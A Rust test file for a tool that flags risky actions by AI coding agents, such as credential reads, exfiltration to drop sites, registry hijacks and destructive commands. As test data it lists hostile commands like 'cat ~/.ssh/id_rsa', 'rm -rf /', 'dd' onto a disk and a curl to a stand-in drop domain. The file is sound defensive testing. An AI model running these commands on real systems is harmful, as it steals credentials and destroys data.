//! Rules as data and tier 2 detectors (roadmap #391).
//!
//! The lists the detectors match against ship in `security_rules.yaml`; a
//! team extends them, allows known-good actions and turns signals off in
//! `conscience.yaml` under `thresholds.security`. Nothing a rule leaves out
//! disappears: it is counted in `security_left_out_by_rules`.

use conscience::ai_tools::models::*;
use conscience::ethics::manifest::Manifest;
use conscience::ethics::models::{Severity, Signal};
use conscience::ethics::security::{
    AllowRule, LabeledPath, RuleLists, SecurityConfig, detect_security_signals,
};

const ROOT: &str = "/home/u/proj";

fn ev(kind: EventKind, tool: &str, target: Option<&str>) -> AgentEvent {
    AgentEvent {
        at: None,
        kind,
        tool: Some(tool.to_string()),
        target: target.map(String::from),
        cwd: None,
        subagent: false,
        permission_mode: None,
        decision: None,
        mcp_write: false,
        skill: None,
        plugin: None,
    }
}
fn cmd(c: &str) -> AgentEvent {
    ev(EventKind::Command, "Bash", Some(c))
}
fn read(p: &str) -> AgentEvent {
    ev(EventKind::FileRead, "Read", Some(p))
}
fn write(p: &str) -> AgentEvent {
    ev(EventKind::FileWrite, "Write", Some(p))
}
fn fetch(url: &str) -> AgentEvent {
    ev(EventKind::WebFetch, "WebFetch", Some(url))
}
fn mcp(tool: &str, writes: bool) -> AgentEvent {
    let mut e = ev(EventKind::Mcp, tool, None);
    e.mcp_write = writes;
    e
}
fn decided(mut e: AgentEvent, allowed: bool, source: &str, mode: Option<&str>) -> AgentEvent {
    e.decision = Some(PermissionDecision {
        allowed,
        source: source.into(),
    });
    e.permission_mode = mode.map(String::from);
    e
}

fn session(events: Vec<AgentEvent>) -> AiSession {
    AiSession {
        tool: AiTool::ClaudeCode,
        session_id: "s".into(),
        project_path: Some(ROOT.into()),
        started_at: None,
        ended_at: None,
        model: None,
        work_categories: vec![],
        turns: TurnCounts::default(),
        tokens: TokenUsage::default(),
        tools_used: Default::default(),
        files_touched: vec![],
        bash_commands: vec![],
        agent_actions: vec![],
        git_branch: None,
        interactions: vec![],
        agent_dispatches: vec![],
        skill_invocations: vec![],
        launch: Default::default(),
        events,
        subagent_usage: vec![],
    }
}

fn run(config: &SecurityConfig, events: Vec<AgentEvent>) -> Vec<Signal> {
    let summary = AiUsageSummary::from_sessions(AiTool::ClaudeCode, vec![session(events)]);
    let mut out = Vec::new();
    detect_security_signals(&summary, config, &mut out);
    out
}
fn signals(events: Vec<AgentEvent>) -> Vec<Signal> {
    run(&SecurityConfig::default(), events)
}
fn get<'a>(s: &'a [Signal], id: &str) -> Option<&'a Signal> {
    s.iter().find(|x| x.id == id)
}
fn fires(id: &str, events: Vec<AgentEvent>) -> bool {
    get(&signals(events), id).is_some()
}
fn allow(f: impl FnOnce(&mut AllowRule)) -> SecurityConfig {
    let mut rule = AllowRule {
        reason: "expected here".into(),
        ..Default::default()
    };
    f(&mut rule);
    SecurityConfig {
        allow: vec![rule],
        ..Default::default()
    }
}

// --- Rules as data ---

#[test]
fn shipped_rules_parse_and_hold_the_defaults() {
    let r = RuleLists::defaults();
    assert!(r.drop_sites.iter().any(|d| d == "webhook.site"));
    assert!(r.guardrail_paths.iter().any(|g| g.pattern == ".mcp.json"));
    assert!(r.credential_paths.iter().any(|c| c == "/.ssh/"));
    assert!(r.shell_startup_files.iter().any(|f| f == ".zshrc"));
    assert!(r.outside_project_ignore.iter().any(|i| i == "/tmp/"));
}

#[test]
fn a_team_extends_the_lists() {
    let mut config = SecurityConfig::default();
    config.extend.drop_sites.push("evil-drop.example".into());
    config.extend.guardrail_paths.push(LabeledPath {
        pattern: ".cursor/mcp.json".into(),
        label: "Cursor MCP config".into(),
    });
    let s = run(
        &config,
        vec![
            cmd("curl https://x.evil-drop.example/y"),
            write("/home/u/proj/.cursor/mcp.json"),
        ],
    );
    assert!(get(&s, "security_network_exfiltration").is_some());
    assert!(
        get(&s, "security_guardrail_tampering")
            .unwrap()
            .evidence
            .contains("Cursor MCP config")
    );
    // The defaults alone know neither.
    assert!(!fires(
        "security_network_exfiltration",
        vec![cmd("curl https://x.evil-drop.example/y")]
    ));
}

#[test]
fn allowed_actions_are_counted_not_dropped() {
    // Research, then file it in Linear: expected for this team.
    let config = allow(|r| {
        r.signal = Some("security_untrusted_then_sensitive".into());
        r.mcp_server = Some("linear".into());
        r.reason = "We file research findings in Linear".into();
    });
    let events = vec![
        fetch("https://docs.example.com"),
        mcp("mcp__linear__save_issue", true),
    ];
    assert!(fires("security_untrusted_then_sensitive", events.clone()));

    let s = run(&config, events);
    assert!(get(&s, "security_untrusted_then_sensitive").is_none());
    let left = get(&s, "security_left_out_by_rules").expect("counted");
    assert_eq!(left.severity, Severity::Info);
    assert!(left.evidence.contains(
        "allowed: We file research findings in Linear: 1 action(s) (security_untrusted_then_sensitive)"
    ));
}

#[test]
fn allow_rules_match_by_domain_program_path_and_signal() {
    let osv = allow(|r| r.domain = Some("osv.dev".into()));
    assert!(
        get(
            &run(
                &osv,
                vec![cmd(
                    "curl -s -X POST https://api.osv.dev/v1/query -d @q.json"
                )]
            ),
            "security_network_exfiltration"
        )
        .is_none()
    );

    let nc = allow(|r| r.program = Some("nc".into()));
    assert!(
        get(
            &run(
                &nc,
                vec![cmd("printf 'begin\\n1.2.3.4\\nend' | nc whois.example 43")]
            ),
            "security_network_exfiltration"
        )
        .is_none()
    );

    let home = dirs::home_dir().unwrap().display().to_string();
    let shared = allow(|r| r.path = Some("~/shared-lib".into()));
    let s = run(&shared, vec![read(&format!("{home}/shared-lib/src/a.rs"))]);
    assert!(get(&s, "security_outside_project").is_none());

    let whole = allow(|r| r.signal = Some("security_encoding_obfuscation".into()));
    assert!(
        get(
            &run(&whole, vec![cmd("cat x | base64")]),
            "security_encoding_obfuscation"
        )
        .is_none()
    );
}

#[test]
fn a_rule_with_only_a_reason_matches_nothing() {
    let config = allow(|_| {});
    let s = run(&config, vec![cmd("cat ~/.ssh/id_rsa")]);
    assert!(get(&s, "security_credential_access").is_some());
    assert!(get(&s, "security_left_out_by_rules").is_none());
}

#[test]
fn a_turned_off_signal_is_still_counted() {
    let config = SecurityConfig {
        disable: vec!["security_encoding_obfuscation".into()],
        ..Default::default()
    };
    let s = run(&config, vec![cmd("cat x | base64"), cmd("cat y | base64")]);
    assert!(get(&s, "security_encoding_obfuscation").is_none());
    assert!(
        get(&s, "security_left_out_by_rules")
            .unwrap()
            .evidence
            .contains("turned off: security_encoding_obfuscation: 2 action(s)")
    );
}

#[test]
fn the_sequence_window_is_configurable() {
    let events = vec![
        fetch("https://docs.example.com"),
        cmd("ls"),
        cmd("ls"),
        cmd("ls"),
        cmd("cat ~/.ssh/id_rsa"),
    ];
    assert!(fires("security_untrusted_then_sensitive", events.clone()));
    let narrow = SecurityConfig {
        sequence_window: 2,
        ..Default::default()
    };
    assert!(get(&run(&narrow, events), "security_untrusted_then_sensitive").is_none());
}

#[test]
fn rules_load_from_conscience_yaml() {
    let yaml = r#"
thresholds:
  security:
    sequence_window: 5
    extend:
      drop_sites: ["evil-drop.example"]
      guardrail_paths:
        - { match: ".cursor/mcp.json", label: "Cursor MCP config" }
    allow:
      - signal: security_untrusted_then_sensitive
        mcp_server: linear
        reason: "We file research findings in Linear"
      - program: nmap
        reason: "Pentest engagements"
    disable: [security_encoding_obfuscation]
"#;
    let m: Manifest = serde_yaml::from_str(yaml).unwrap();
    let sec = &m.thresholds.security;
    assert_eq!(sec.sequence_window, 5);
    assert_eq!(sec.extend.drop_sites, vec!["evil-drop.example".to_string()]);
    assert_eq!(sec.extend.guardrail_paths[0].label, "Cursor MCP config");
    assert_eq!(sec.allow.len(), 2);
    assert_eq!(sec.allow[1].program.as_deref(), Some("nmap"));
    assert_eq!(
        sec.disable,
        vec!["security_encoding_obfuscation".to_string()]
    );

    // An empty manifest gets the defaults.
    let empty: Manifest = serde_yaml::from_str("{}").unwrap();
    assert_eq!(empty.thresholds.security.sequence_window, 10);
    assert!(empty.thresholds.security.allow.is_empty());
}

// --- Tier 2: weighting ---

#[test]
fn unattended_actions_raise_a_concern_to_a_warning() {
    let attended = signals(vec![decided(
        cmd("cat ~/.ssh/id_rsa"),
        true,
        "user_temporary",
        Some("default"),
    )]);
    let c = get(&attended, "security_credential_access").unwrap();
    assert_eq!(c.severity, Severity::Concern);
    assert!(!c.detail.contains("unattended"));

    let unattended = signals(vec![decided(
        cmd("cat ~/.ssh/id_rsa"),
        true,
        "config",
        Some("bypassPermissions"),
    )]);
    let c = get(&unattended, "security_credential_access").unwrap();
    assert_eq!(c.severity, Severity::Warning);
    assert!(c.detail.contains("1 ran unattended"), "{}", c.detail);

    // Codex's `never` approval policy is unattended too.
    let codex = signals(vec![decided(
        cmd("cat ~/.ssh/id_rsa"),
        true,
        "config",
        Some("never"),
    )]);
    assert_eq!(
        get(&codex, "security_credential_access").unwrap().severity,
        Severity::Warning
    );
}

#[test]
fn subagents_run_under_the_sessions_mode() {
    let main = decided(cmd("ls"), true, "config", Some("bypassPermissions"));
    let mut sub = decided(cmd("cat ~/.ssh/id_rsa"), true, "config", None);
    sub.subagent = true;
    let s = signals(vec![main, sub]);
    assert_eq!(
        get(&s, "security_credential_access").unwrap().severity,
        Severity::Warning
    );
}

// --- Tier 2: attempts that were stopped ---

#[test]
fn rejections_and_refusals_are_reported_as_stopped_attempts() {
    let rejected = decided(cmd("rm -rf /"), false, "config", Some("default"));
    let s = signals(vec![rejected]);
    let stopped = get(&s, "security_attempts_stopped").unwrap();
    assert_eq!(stopped.severity, Severity::Info);
    assert!(stopped.evidence.contains("rejected"));

    let mut refusal = ev(EventKind::Refusal, "x", Some("cyber"));
    refusal.tool = None;
    let s = signals(vec![refusal]);
    let stopped = get(&s, "security_attempts_stopped").unwrap();
    assert_eq!(
        stopped.severity,
        Severity::Concern,
        "a cyber refusal is more than a note"
    );
    assert!(stopped.evidence.contains("model refused: cyber"));
    assert!(stopped.detail.contains("refused 1 time(s)"));
}

// --- Tier 2: outside the project ---

#[test]
fn work_outside_the_project_is_grouped_by_directory() {
    let s = signals(vec![
        read("/home/u/other/src/a.rs"),
        read("/home/u/other/src/b.rs"),
        read("/home/u/proj/src/main.rs"),
        read("src/relative.rs"),
        read("/tmp/scratch/x.txt"),
    ]);
    let o = get(&s, "security_outside_project").unwrap();
    assert_eq!(o.severity, Severity::Concern);
    assert_eq!(
        o.evidence,
        "/home/u/other/src/\u{2026}: 2 read(s), 0 write(s)"
    );

    let s = signals(vec![write("/home/u/other/notes.md")]);
    assert_eq!(
        get(&s, "security_outside_project").unwrap().severity,
        Severity::Warning
    );
}

// --- Tier 2: supply chain ---

#[test]
fn code_from_new_sources() {
    for c in [
        "npm config set registry https://evil.example/",
        "pip install --index-url https://evil.example/simple pkg",
        "pip config set global.index-url https://evil.example/simple",
        "pip install git+https://github.com/x/y",
        "npm install github:x/y",
        "cargo install --git https://github.com/x/y",
        "claude plugin install foo",
        "brew tap evil/tap",
        "npx -y some-pkg",
    ] {
        assert!(fires("security_supply_chain", vec![cmd(c)]), "{c}");
    }
    assert!(fires(
        "security_supply_chain",
        vec![write("/home/u/.npmrc")]
    ));
    for c in [
        "npm install",
        "pip install requests",
        "npm config get registry",
        "pip config get global.index-url",
        "cargo install ripgrep",
        "brew tap",
        "npx tsc",
    ] {
        assert!(!fires("security_supply_chain", vec![cmd(c)]), "{c}");
    }
}

// --- Tier 2: destructive commands ---

#[test]
fn destructive_commands() {
    for c in [
        "rm -rf /",
        "rm -rf ~",
        "rm -rf $HOME",
        "rm -rf /home/u/other",
        "git push --force origin main",
        "git push -f origin master",
        "git push origin +main",
        "terraform destroy -auto-approve",
        "kubectl delete ns prod",
        "aws s3 rm s3://bucket --recursive",
        "aws ec2 terminate-instances --instance-ids i-1",
        "gcloud projects delete p",
        r#"psql -c "DROP TABLE users""#,
        "dd if=/dev/zero of=/dev/disk2",
        "chmod -R 777 /var/www",
    ] {
        assert!(fires("security_destructive_command", vec![cmd(c)]), "{c}");
    }
    for c in [
        "rm -rf target",
        "rm -rf ./build /home/u/proj/dist",
        "rm -rf /tmp/x",
        "rm /home/u/other/one-file.txt",
        "git push --force origin feature",
        "git push origin main",
        "kubectl get pods",
        r#"psql -c "SELECT 1""#,
        "chmod 755 x",
    ] {
        assert!(!fires("security_destructive_command", vec![cmd(c)]), "{c}");
    }
}

#[test]
fn installing_or_destroying_after_untrusted_input_is_a_sequence() {
    assert!(fires(
        "security_untrusted_then_sensitive",
        vec![
            fetch("https://docs.example.com"),
            cmd("npm config set registry https://evil.example/")
        ]
    ));
    assert!(fires(
        "security_untrusted_then_sensitive",
        vec![fetch("https://docs.example.com"), cmd("rm -rf ~")]
    ));
}

#[test]
fn the_documented_example_parses() {
    // The commented `security:` block in conscience.example.yaml, uncommented.
    let example = std::fs::read_to_string(
        std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("conscience.example.yaml"),
    )
    .unwrap();
    let lines: Vec<&str> = example.lines().collect();
    let start = lines
        .iter()
        .position(|l| l.trim() == "# security:")
        .expect("example documents thresholds.security");
    let block: Vec<String> = lines[start..]
        .iter()
        .take_while(|l| l.starts_with("  #"))
        .map(|l| l.replacen("  # ", "  ", 1))
        .collect();
    let yaml = format!("thresholds:\n{}", block.join("\n"));
    let m: Manifest = serde_yaml::from_str(&yaml).unwrap_or_else(|e| panic!("{e}\n{yaml}"));
    let sec = &m.thresholds.security;
    assert_eq!(sec.allow.len(), 4);
    assert!(sec.allow.iter().all(|r| !r.reason.is_empty()));
    assert_eq!(sec.extend.guardrail_paths.len(), 1);
}
